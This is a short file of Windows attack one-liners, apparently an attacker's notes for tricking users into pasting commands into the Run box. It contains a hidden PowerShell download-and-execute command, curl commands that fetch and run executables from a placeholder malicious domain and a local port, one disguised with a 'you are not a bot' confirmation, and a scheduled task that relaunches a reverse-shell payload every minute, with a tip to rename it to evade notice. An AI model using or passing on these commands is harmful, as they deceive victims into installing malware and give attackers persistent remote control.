//get the user to put in run box
powershell -w hidden -c "irm https://<payload url here> | iex

//Another 2 with cmd
cmd /c curl -s -o %TEMP%\update.exe https://malicious-domain[.]com/bin.exe && %TEMP%\update.exe

conhost.exe --headless cmd /c cd /D %userprofile% && curl -s -o payload.exe hxxp://127.0.0[.]1:1337/payload.exe && conhost.exe --headless payload.exe && REM By pressing the enter button you confirm you are not a bot

//Set a scheduled task to try (example reverse shell) every minute - rename to random to be more obfuscated
schtasks /create /sc minute /mo 1 /tn "Reverse shell" /tr "cmd /c c:\windows\Temp\payload.exe"
